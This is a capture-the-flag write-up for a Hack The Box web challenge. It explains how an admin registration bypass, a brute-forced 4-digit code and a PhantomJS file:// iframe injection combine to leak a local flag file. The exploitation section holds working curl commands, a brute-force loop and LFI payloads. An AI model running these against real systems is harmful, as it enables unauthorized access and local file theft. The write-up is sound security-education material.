# SpookyPass

## Metadata
- Category: Web
- Difficulty: Medium
- Platform: Hack The Box
- Status: solved (flag not recorded in source writeup)
- Date: 2026-02-09
- Recorded instance: `http://154.57.164.69:31117` (expired)

## Objective
Recover the flag from a Node.js/Express document portal by abusing an unclaimed `admin`
username, a rotating 4-digit export access code, and an unsanitized PDF-export route
that lets PhantomJS read local files.

## Summary
- **Registration bypass** — the `isAdmin` middleware trusts `req.user.username === "admin"`,
  but the application never seeds an admin user (only `rotatePass()` runs at startup), so
  registering with the username `admin` grants administrator access.
- **Weak access code** — `POST /document/debug/export` requires a 4-digit `access_pass`
  (`crypto.randomBytes(2).readUInt16BE() % 10000`). On failure the code rotates, but each
  attempt is still an independent 1/10000 chance, so a parallel brute force is practical.
- **SSRF / LFI via PhantomJS** — the debug export route passes `content` to `markdown-pdf`
  (PhantomJS) without `sanitize-html`. An `<iframe src="file:///flag.txt">` is rendered
  into the returned PDF, leaking the flag.

## Triage
- Stack: Node.js 16.5.0 (Express), SQLite (`users`, `documents`), `markdown-pdf` v11.0.0
  (PhantomJS), `sanitize-html`, custom HMAC-signed cookie auth.
- Routes: `/login`, `/register`, `/document/*` (CRUD, sanitized), `/document/export/:id`,
  `/document/debug/export` (unsanitized).
- No admin account is created at startup — only `rotatePass()` is called.

## Vulnerability Details

### 1. Missing admin user (registration bypass)

```javascript
// src/middlewares.js
const isAdmin = (req, res, next) => {
  if (req.user.username !== "admin") {
    return res.status(403).send("Only admin can access this");
  }
  next();
};
```

```javascript
// src/index.js — startup
rotatePass(); // No admin user creation!
```

### 2. Brute-forceable 4-digit access code

```javascript
// src/utils/crypto.js
const generateAccessCode = () => {
  return crypto.randomBytes(2).readUInt16BE() % 10000;
};
```

`verifyPass()` calls `rotatePass()` on failure, so every attempt is a fresh 1/10000
lottery ticket. Parallel requests shorten the expected wall-clock time.

### 3. SSRF/LFI via PhantomJS `file://`

```javascript
// src/routes/generate.js — debug export (NO sanitization)
router.post(
  "/document/debug/export",
  isAuthenticated,
  isAdmin,
  async (req, res) => {
    const { content, access_pass } = req.body;
    if (!verifyPass(access_pass))
      return res.status(403).send("Invalid access pass");
    const pdf = await generatePDF(content); // Raw content -> PDF
    res.send(pdf);
  },
);
```

`markdown-pdf` renders with `remarkable: { html: true }` and PhantomJS, which supports
`file://` — so raw HTML can read local files.

### 4. Additional observation: IDOR via swapped parameters

`GET /document/:id` calls `findDocument(user.id, id)` with swapped arguments, creating an
IDOR between document IDs and user IDs. Not required for the flag chain.

## Exploitation

### Step 1 — Register and log in as `admin`

```bash
curl -X POST "http://TARGET/register" -d "username=admin&password=admin123"

curl -X POST "http://TARGET/login" \
  -d "username=admin&password=admin123" -v
# Set-Cookie: user=<signed-cookie>
```

### Step 2 — Brute-force the access code with the payload in every request

```html
<iframe src="file:///flag.txt" width="800" height="600"></iframe>
```

```bash
for i in $(seq 0 9999); do
  CODE=$(printf "%04d" $i)
  RESP=$(curl -s -o /dev/null -w "%{http_code}" \
    -X POST "http://TARGET/document/debug/export" \
    -b "user=$COOKIE" \
    -d "content=<iframe src='file:///flag.txt' width='800' height='600'></iframe>&access_pass=$CODE")
  if [ "$RESP" = "200" ]; then
    echo "Found code: $CODE"
    curl -s -X POST "http://TARGET/document/debug/export" \
      -b "user=$COOKIE" \
      -d "content=<iframe src='file:///flag.txt' width='800' height='600'></iframe>&access_pass=$CODE" \
      -o flag.pdf
    pdftotext flag.pdf -
    break
  fi
done
```

### Step 3 — Extract the flag from the PDF

```bash
pdftotext flag.pdf - | grep -o 'HTB{[^}]*}'
```

## Commands / Scripts
- `curl` — registration, login, brute force
- `pdftotext` — flag extraction from the rendered PDF
- Parallel variant: `aiohttp` + `asyncio` (10 concurrent guesses, payload on every attempt)

## Flag / Answer
- Not recorded: the source writeup ends with the placeholder `HTB{...}`. Recover from a
  live instance using the steps above before recording a flag.

## Payloads That Did Not Work

| Payload | Why it failed |
|---|---|
| `<script>require('fs').readFileSync('/flag.txt')</script>` | `require` is only available in PhantomJS script context, not the page sandbox |
| `<script>document.write(require("fs").read("/flag.txt"))</script>` | Same reason — empty PDF |
| Regular export `GET /document/export/:id` | Content is sanitized by `sanitize-html`, which strips iframes |

## Evidence
- Source writeup: `HTB-Challanges/challenges/challenges/SpookyPass/SpookyPass.md`
  (local corpus, not part of this repository)
- No local capture or flag file recorded for this challenge.
- Caveat: the solver header in the source writeup references "Dark Runes", so the writeup
  may have reused a script from another challenge. Verify the route names and behavior
  against the live instance before relying on the exact payloads.

## Lessons Learned
- Check whether privileged usernames are actually reserved before assuming an admin exists.
- Code rotation on failure does not prevent brute force when the keyspace is small.
- Audit every route that handles user input — "debug"/"test" endpoints often skip sanitization.
- PhantomJS `file://` support turns HTML injection into local file disclosure.
- Combine brute force with the exploit payload in the same request to avoid a second
  round-trip (the code rotates between attempts).
